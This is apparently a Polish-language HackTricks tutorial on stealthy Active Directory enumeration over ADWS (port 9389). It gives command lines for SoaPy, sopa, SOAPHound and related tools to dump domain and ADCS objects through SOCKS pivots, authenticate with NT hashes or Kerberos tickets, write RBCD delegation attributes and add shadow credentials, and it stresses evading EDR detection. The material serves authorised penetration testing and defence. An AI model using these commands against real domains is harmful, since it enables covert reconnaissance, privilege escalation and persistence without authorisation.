# <span class="translation-source-anchor" id="active-directory-web-services-adws-enumeration--stealth-collection"></span>Enumeracja Active Directory Web Services (ADWS) i skryte pozyskiwanie danych

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="what-is-adws"></span>Czym jest ADWS?

Active Directory Web Services (ADWS) jest **domyślnie włączona na każdym kontrolerze domeny od systemu Windows Server 2008 R2** i nasłuchuje na porcie TCP **9389**.  Wbrew nazwie **nie jest używany protokół HTTP**.  Zamiast tego usługa udostępnia dane w stylu LDAP za pośrednictwem stosu zastrzeżonych protokołów ramkowych .NET:<sup>[[1]](#references)[[6]](#references)[[7]](#references)</sup>

* MC-NBFX → MC-NBFSE → MS-NNS → MC-NMF

Ponieważ ruch jest enkapsulowany w tych binarnych ramkach SOAP i przesyłany przez rzadko używany port, **enumeracja za pośrednictwem ADWS jest znacznie mniej narażona na inspekcję, filtrowanie lub wykrycie na podstawie sygnatur niż klasyczny ruch LDAP na portach 389 i 636**.  Dla operatorów oznacza to:<sup>[[1]](#references)[[7]](#references)</sup>

* Bardziej skryty rekonesans – zespoły Blue Team często koncentrują się na zapytaniach LDAP.
* Możliwość pozyskiwania danych z **hostów innych niż Windows (Linux, macOS)** przez tunelowanie ruchu 9389/TCP przez serwer proxy SOCKS.
* Te same dane, które można uzyskać przez LDAP (użytkownicy, grupy, listy ACL, schemat itp.), oraz możliwość wykonywania **zapisów** (np. `msDs-AllowedToActOnBehalfOfOtherIdentity` na potrzeby **RBCD**).

Interakcje z ADWS są realizowane za pomocą WS-Enumeration: każde zapytanie rozpoczyna się komunikatem `Enumerate`, który definiuje filtr/atrybuty LDAP i zwraca GUID `EnumerationContext`, po którym następuje co najmniej jeden komunikat `Pull`, przesyłający wyniki w oknie o rozmiarze określonym przez serwer.<sup>[[7]](#references)</sup> Konteksty wygasają po około 30 minutach, dlatego narzędzia muszą stronicować wyniki lub dzielić filtry (zapytania z prefiksem dla każdego CN), aby uniknąć utraty stanu.<sup>[[8]](#references)</sup> Przy pobieraniu deskryptorów zabezpieczeń należy użyć kontrolki `LDAP_SERVER_SD_FLAGS_OID`, aby pominąć SACL, w przeciwnym razie ADWS po prostu pomija atrybut `nTSecurityDescriptor` w odpowiedzi SOAP.

> UWAGA: ADWS jest również używany przez wiele narzędzi RSAT z interfejsem graficznym i PowerShell, więc jego ruch może być trudny do odróżnienia od legalnej aktywności administratorów.

## <span class="translation-source-anchor" id="soapy--native-python-client"></span>SoaPy – natywny klient w Pythonie

[SoaPy](https://github.com/logangoins/soapy) to **pełna implementacja stosu protokołu ADWS napisana w czystym Pythonie**.  Tworzy ramki NBFX/NBFSE/NNS/NMF bajt po bajcie, umożliwiając pozyskiwanie danych z systemów uniksopodobnych bez korzystania ze środowiska .NET.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-features"></span>Najważniejsze funkcje

* Obsługa **połączeń przez serwer proxy SOCKS** (przydatne w przypadku implantów C2).
* Szczegółowe filtry wyszukiwania, identyczne jak w LDAP: `-q '(objectClass=user)'`.
* Ukierunkowane operacje **zapisu** dotyczące RBCD, SPN, flag kont i poświadczeń klucza.<sup>[[2]](#references)</sup>
* Dane wyjściowe SOAPy można przetworzyć za pomocą **BOFHound** i zaimportować do BloodHound.<sup>[[2]](#references)[[3]](#references)</sup>
* Flaga `--parse` formatuje znaczniki czasu i `userAccountControl`, gdy wymagana jest czytelna dla człowieka postać danych.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="targeted-collection-flags--write-operations"></span>Flagi ukierunkowanego pozyskiwania danych i operacje zapisu

SoaPy zawiera starannie dobrane przełączniki, które odwzorowują najczęstsze zadania wyszukiwania w LDAP za pośrednictwem ADWS: `--users`, `--computers`, `--groups`, `--spns`, `--asreproastable`, `--admins`, `--constrained`, `--unconstrained`, `--rbcds`, a także surowe opcje `--query` / `--filter` do tworzenia niestandardowych zapytań. Połącz je z prymitywami zapisu, takimi jak `--rbcd <source>` (ustawia `msDs-AllowedToActOnBehalfOfOtherIdentity`), `--spn <service/cn>` (przygotowanie SPN do ukierunkowanego ataku Kerberoasting) oraz `--asrep` (ustawia flagę `DONT_REQ_PREAUTH` w atrybucie `userAccountControl`).<sup>[[2]](#references)</sup>

Przykład wyszukiwania ukierunkowanych SPN, które zwraca tylko `samAccountName` i `servicePrincipalName`:

```bash
SOAPy corp.local/alice:'Winter2025!'@dc01.corp.local \
      --spns -f samAccountName,servicePrincipalName --parse
```

Użyj tego samego hosta i poświadczeń, aby od razu wykorzystać ustalenia: zrzucić obiekty już skonfigurowane na potrzeby RBCD za pomocą `--rbcds`, a następnie zastosować `--rbcd add --rbcd-source 'WEBSRV01$' --rbcd-target 'FILE01$'`, aby przygotować łańcuch delegowania ograniczonego opartego na zasobach (pełny opis ścieżki nadużycia znajduje się w artykule [Delegowanie ograniczone oparte na zasobach](resource-based-constrained-delegation.md)).<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="installation-operator-host"></span>Instalacja (host operatora)

Zainstaluj bieżącą wersję interfejsu CLI SOAPy z repozytorium projektu; w systemach uniksopodobnych nazwa pliku wykonywalnego rozróżnia wielkość liter.<sup>[[2]](#references)[[9]](#references)</sup>

```bash
pipx install git+https://github.com/logangoins/SOAPy
```

### <span class="translation-source-anchor" id="ticket-only-collection-through-a-socks-pivot"></span>Zbieranie danych wyłącznie na podstawie biletu przez węzeł SOCKS

Jeśli uzyskany dostęp zapewnia bilet Kerberos, ale nie hasło w postaci jawnej, przekonwertuj bilet `.kirbi` na `ccache`, zgodnie z opisem w artykule [Pass the Ticket](pass-the-ticket.md), a następnie wskaż ten plik pamięci podręcznej w SOAPy. Biletu do usługi LDAP kontrolera domeny można użyć w udokumentowanym przepływie pracy SOAPy ADWS; kieruj zarówno ruch ADWS, jak i Kerberos przez węzeł pośredniczący.<sup>[[9]](#references)</sup>

```bash
KRB5CCNAME=ticket.ccache proxychains4 SOAPy -k \
  corp.local/alice@dc01.corp.local -q '(objectClass=computer)'
```

### <span class="translation-source-anchor" id="shadow-credentials-over-adws"></span>Poświadczenia Shadow przez ADWS

Jeśli bieżący podmiot zabezpieczeń może zapisywać atrybut `msDS-KeyCredentialLink` obiektu docelowego, SOAPy może dodać poświadczenie klucza za pośrednictwem ADWS i wyeksportować odpowiadający mu plik PFX. Zapisz zwrócony identyfikator DeviceID, aby precyzyjnie usunąć wpis zamiast czyścić cały atrybut. Użyj pliku PFX do PKINIT, zgodnie z opisem w artykule [Shadow Credentials](acl-persistence-abuse/shadow-credentials.md).<sup>[[10]](#references)</sup>

```bash
SOAPy corp.local/alice:'<PASSWORD>'@dc01.corp.local \
  --shadow-creds add --shadow-target targetuser
# After use, remove only the DeviceID returned by the add action:
SOAPy corp.local/alice:'<PASSWORD>'@dc01.corp.local \
  --shadow-creds remove --shadow-target targetuser --device-id '<DEVICE_ID>'
```

## <span class="translation-source-anchor" id="adwsdomaindump--ldapdomaindump-over-adws-linuxwindows"></span>ADWSDomainDump – LDAPDomainDump przez ADWS (Linux/Windows)

* Fork narzędzia `ldapdomaindump`, który zastępuje zapytania LDAP wywołaniami ADWS przez TCP/9389, aby ograniczyć wykrywanie na podstawie sygnatur LDAP.
* Wykonuje wstępne sprawdzenie dostępności portu 9389, chyba że podano `--force` (pomija test, gdy skanowanie portów jest głośne lub filtrowane).
* W pliku README opisano pomyślne obejście zabezpieczeń Microsoft Defender for Endpoint i CrowdStrike Falcon podczas testów.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>Instalacja

```bash
pipx install .
```

### <span class="translation-source-anchor" id="usage"></span>Użycie

```bash
adwsdomaindump -u 'thewoods.local\mathijs.verschuuren' -p 'password' -n 10.10.10.1 dc01.thewoods.local
```

Typowe logi wyjściowe odnotowują sprawdzenie dostępności portu 9389, nawiązanie połączenia ADWS oraz początek i koniec zrzutu:

```text
[*] Connecting to ADWS host...
[+] ADWS port 9389 is reachable
[*] Binding to ADWS host
[+] Bind OK
[*] Starting domain dump
[+] Domain dump finished
```

## <span class="translation-source-anchor" id="sopa---a-practical-client-for-adws-in-golang"></span>Sopa — praktyczny klient ADWS w języku Golang

Podobnie jak soapy, [sopa](https://github.com/Macmod/sopa) implementuje stos protokołu ADWS (MS-NNS + MC-NMF + SOAP) w języku Golang, udostępniając flagi wiersza poleceń do wykonywania wywołań ADWS, takich jak:<sup>[[5]](#references)</sup>

* **Wyszukiwanie i pobieranie obiektów** — `query` / `get`
* **Cykl życia obiektów** — `create [user|computer|group|ou|container|custom]` i `delete`
* **Edycja atrybutów** - `attr [add|replace|delete]`
* **Zarządzanie kontem** - `set-password` / `change-password`
* oraz inne, takie jak `groups`, `members`, `optfeature`, `info [version|domain|forest|dcs]` itd.

### <span class="translation-source-anchor" id="protocol-mapping-highlights"></span>Najważniejsze informacje o mapowaniu protokołów

* Wyszukiwania w stylu LDAP są wykonywane za pomocą **WS-Enumeration** (`Enumerate` + `Pull`) z projekcją atrybutów, kontrolą zakresu (Base/OneLevel/Subtree) i stronicowaniem.
* Pobieranie pojedynczego obiektu odbywa się za pomocą **WS-Transfer** `Get`; zmiany atrybutów — za pomocą `Put`, a usuwanie — za pomocą `Delete`.
* Tworzenie wbudowanych obiektów odbywa się za pomocą **WS-Transfer ResourceFactory**; do obiektów niestandardowych służy **IMDA AddRequest** oparty na szablonach YAML.
* Operacje na hasłach to akcje **MS-ADCAP** (`SetPassword`, `ChangePassword`).<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="unauthenticated-metadata-discovery-mex"></span>Odkrywanie metadanych bez uwierzytelniania (mex)

ADWS udostępnia WS-MetadataExchange bez poświadczeń, co pozwala szybko sprawdzić, czy usługa jest dostępna, przed uwierzytelnieniem:<sup>[[5]](#references)</sup>

```bash
sopa mex --dc <DC>
```

### <span class="translation-source-anchor" id="dnsdc-discovery--kerberos-targeting-notes"></span>Uwagi dotyczące wykrywania DNS/DC i kierowania Kerberos

Sopa może wykrywać kontrolery domeny za pomocą rekordów SRV, jeśli pominięto `--dc` i podano `--domain`. Zapytania są wysyłane w tej kolejności, a następnie używany jest cel o najwyższym priorytecie:<sup>[[5]](#references)</sup>

```text
_ldap._tcp.<domain>
_kerberos._tcp.<domain>
```

W praktyce warto używać resolvera kontrolowanego przez kontroler domeny, aby uniknąć błędów w środowiskach podzielonych na segmenty:

* Użyj `--dns <DC-IP>`, aby **wszystkie** zapytania SRV/PTR i zapytania o przekazywanie nazw przechodziły przez DNS kontrolera domeny.
* Użyj `--dns-tcp`, gdy UDP jest blokowany lub odpowiedzi SRV są duże.
* Jeśli `--dc` jest adresem IP, sopa zawsze wykonuje wyszukiwanie **zwrotnego rekordu PTR** : filtr adresu ADWS `wsa:To` wymaga nazwy FQDN nawet bez Kerberos. Jeśli brakuje strefy odwrotnej, podaj bezpośrednio nazwę FQDN kontrolera domeny.<sup>[[5]](#references)</sup>

Przykład (IP + Kerberos, wymuszone użycie DNS przez kontroler domeny):

```bash
sopa info version --dc 192.168.1.10 --dns 192.168.1.10 -k --domain corp.local -u user -p pass
```

### <span class="translation-source-anchor" id="auth-material-options"></span>Opcje materiału uwierzytelniającego

Oprócz haseł jawnym tekstem sopa obsługuje **skróty NT**, **klucze AES Kerberos**, **ccache** oraz **certyfikaty PKINIT** (PFX lub PEM) do uwierzytelniania w ADWS. Użycie `--aes-key`, `-c` (ccache) lub opcji opartych na certyfikatach oznacza użycie Kerberos.<sup>[[5]](#references)</sup>

```bash
# NT hash
sopa --dc <DC> -d <DOMAIN> -u <USER> -H <NT_HASH> query --filter '(objectClass=user)'

# Kerberos ccache
sopa --dc <DC> -d <DOMAIN> -u <USER> -c <CCACHE> info domain
```

### <span class="translation-source-anchor" id="custom-object-creation-via-templates"></span>Tworzenie niestandardowych obiektów za pomocą szablonów

Polecenie `create custom` dla dowolnych klas obiektów korzysta z szablonu YAML mapowanego na IMDA `AddRequest`:<sup>[[5]](#references)</sup>

* `parentDN` i `rdn` określają kontener oraz względną nazwę DN.
* `attributes[].name` obsługuje `cn` lub nazwę z przestrzenią nazw, np. `addata:cn`.
* `attributes[].type` akceptuje `string|int|bool|base64|hex` lub jawne `xsd:*`.
* **Nie** uwzględniaj `ad:relativeDistinguishedName` ani `ad:container-hierarchy-parent`; sopa dodaje je automatycznie.
* Wartości `hex` są konwertowane na `xsd:base64Binary`; użyj `value: ""`, aby ustawić pusty ciąg.

## <span class="translation-source-anchor" id="soaphound--high-volume-adws-collection-windows"></span>SOAPHound – zbieranie danych z ADWS na dużą skalę (Windows)

[FalconForce SOAPHound](https://github.com/FalconForceTeam/SOAPHound) to moduł zbierający dane w .NET, który przeprowadza wszystkie interakcje LDAP za pośrednictwem ADWS i generuje pliki JSON zgodne z BloodHound v4. Najpierw tworzy pełną pamięć podręczną `objectSid`, `objectGUID`, `distinguishedName` i `objectClass` (`--buildcache`), a następnie wykorzystuje ją ponownie podczas zbierania dużej ilości danych za pomocą `--bhdump`, `--certdump` (ADCS) lub `--dnsdump` (DNS zintegrowany z AD), dzięki czemu kontroler domeny opuszcza tylko około 35 kluczowych atrybutów. AutoSplit (`--autosplit --threshold <N>`) automatycznie dzieli zapytania według prefiksu CN, aby nie przekroczyć 30-minutowego limitu czasu EnumerationContext w dużych lasach.<sup>[[8]](#references)</sup>

Typowy przebieg pracy na maszynie wirtualnej operatora dołączonej do domeny:

```powershell
# Build cache (JSON map of every object SID/GUID)
SOAPHound.exe --buildcache -c C:\temp\corp-cache.json

# BloodHound collection in autosplit mode, skipping LAPS noise
SOAPHound.exe -c C:\temp\corp-cache.json --bhdump --autosplit --threshold 1200 --nolaps -o C:\temp\BH-output

# ADCS & DNS enrichment for ESC chains
SOAPHound.exe -c C:\temp\corp-cache.json --certdump -o C:\temp\BH-output
SOAPHound.exe --dnsdump -o C:\temp\dns-snapshot
```

Wyeksportowane pliki JSON można bezpośrednio wykorzystać w przepływach pracy SharpHound/BloodHound — pomysły na dalszą analizę grafów znajdziesz w [metodologii BloodHound](bloodhound.md). AutoSplit zwiększa niezawodność SOAPHound w lasach obejmujących miliony obiektów, a jednocześnie ogranicza liczbę zapytań w porównaniu z migawkami w stylu ADExplorer.

## <span class="translation-source-anchor" id="stealth-ad-collection-workflow"></span>Przebieg pracy podczas ukrytego zbierania danych z AD

Poniższy przebieg pracy pokazuje, jak wyliczać **obiekty domeny i ADCS** przez ADWS, konwertować je do formatu JSON BloodHound i wyszukiwać ścieżki ataków oparte na certyfikatach — wszystko z poziomu systemu Linux:

1. **Przekieruj ruch tunelu na porcie 9389/TCP** z sieci docelowej do swojego komputera (np. za pomocą Chisel, Meterpreter, dynamicznego przekierowania portów SSH itp.). Przekieruj surowy ruch klienta TCP przez SOCKS za pomocą `proxychains4 SOAPy ...` (skonfiguruj adres SOCKS5 w pliku `proxychains4.conf`); `HTTPS_PROXY` nie pośredniczy w tym protokole niebędącym HTTP.<sup>[[9]](#references)</sup>

2. **Zbierz obiekt domeny głównej:**

```bash
proxychains4 SOAPy ludus.domain/jdoe:'P@ssw0rd'@10.2.10.10 \
      -q '(objectClass=domain)' \
      | tee data/domain.log
```

3. **Zbierz obiekty związane z ADCS z NC konfiguracji:**

```bash
proxychains4 SOAPy ludus.domain/jdoe:'P@ssw0rd'@10.2.10.10 \
      -dn 'CN=Configuration,DC=ludus,DC=domain' \
      -q '(|(objectClass=pkiCertificateTemplate)(objectClass=CertificationAuthority)(objectClass=pkiEnrollmentService)(objectClass=msPKI-Enterprise-Oid))' \
      | tee data/adcs.log
```

4. **Przekonwertuj dane do formatu BloodHound:**

```bash
bofhound -i data --zip   # produces BloodHound.zip
```

5. **Prześlij plik ZIP** w interfejsie graficznym BloodHound i uruchom zapytania cypher, takie jak `MATCH (u:User)-[:Can_Enroll*1..]->(c:CertTemplate) RETURN u,c`, aby ujawnić ścieżki eskalacji uprawnień związane z certyfikatami (ESC1, ESC8 itp.).

### <span class="translation-source-anchor" id="writing-msds-allowedtoactonbehalfofotheridentity-rbcd"></span>Zapisywanie atrybutu `msDs-AllowedToActOnBehalfOfOtherIdentity` (RBCD)

Mając uprawnienia do zapisu w obiekcie komputera docelowego, użyj akcji RBCD w SOAPy zamiast przekazywać surowy ciąg deskryptora zabezpieczeń. W tym przykładzie `WEBSRV01$` to kontrolowane źródło, a `FILE01$` to cel, którego atrybut zostanie zmieniony.<sup>[[2]](#references)</sup>

```bash
SOAPy ludus.domain/jdoe:'P@ssw0rd'@dc.ludus.domain \
      --rbcd add --rbcd-source 'WEBSRV01$' --rbcd-target 'FILE01$'
```

Kontynuuj łańcuch Kerberos S4U w sekcji [delegacja ograniczona oparta na zasobach](resource-based-constrained-delegation.md).

## <span class="translation-source-anchor" id="tooling-summary"></span>Podsumowanie narzędzi

| Cel | Narzędzie | Uwagi |
|---------|------|-------|
| Enumeracja ADWS | [SoaPy](https://github.com/logangoins/soapy) | Python, SOCKS, odczyt/zapis |
| Zrzut ADWS dużej ilości danych | [SOAPHound](https://github.com/FalconForceTeam/SOAPHound) | .NET, najpierw pamięć podręczna, tryby BH/ADCS/DNS |
| Import do BloodHound | [BOFHound](https://github.com/bohops/BOFHound) | Konwertuje logi SoaPy/ldapsearch |
| Przejęcie certyfikatu | [Certipy](https://github.com/ly4k/Certipy) | Można przekierować przez ten sam SOCKS |
| Enumeracja ADWS i zmiany obiektów | [sopa](https://github.com/Macmod/sopa) | Uniwersalny klient do obsługi znanych punktów końcowych ADWS — umożliwia enumerację, tworzenie obiektów, modyfikowanie atrybutów i zmianę haseł |



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [SpecterOps – Pamiętaj o SOAP(y) – przewodnik operatora po ukrytym zbieraniu danych Active Directory za pomocą ADWS](https://specterops.io/blog/2025/07/25/make-sure-to-use-soapy-an-operators-guide-to-stealthy-ad-collection-using-adws/)
- [2] [SoaPy w serwisie GitHub](https://github.com/logangoins/soapy)
- [3] [BOFHound w serwisie GitHub](https://github.com/bohops/BOFHound)
- [4] [ADWSDomainDump w serwisie GitHub](https://github.com/mverschu/adwsdomaindump)
- [5] [Sopa w serwisie GitHub](https://github.com/Macmod/sopa)
- [6] [Microsoft – specyfikacje MC-NBFX, MC-NBFSE, MS-NNS, MC-NMF](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nbfx/)
- [7] [IBM X-Force Red – Ukryta enumeracja środowisk Active Directory za pomocą ADWS](https://logan-goins.com/2025-02-21-stealthy-enum-adws/)
- [8] [FalconForce – Narzędzie SOAPHound do zbierania danych Active Directory przez ADWS](https://falconforce.nl/soaphound-tool-to-collect-active-directory-data-via-adws/)
- [9] [Wiki SOAPy – rozpoznanie](https://github.com/logangoins/SOAPy/wiki/Recon)
- [10] [Wiki SOAPy – działania po eksploatacji](https://github.com/logangoins/SOAPy/wiki/Post%E2%80%90Exploitation)
{{#include ../../banners/hacktricks-training.md}}
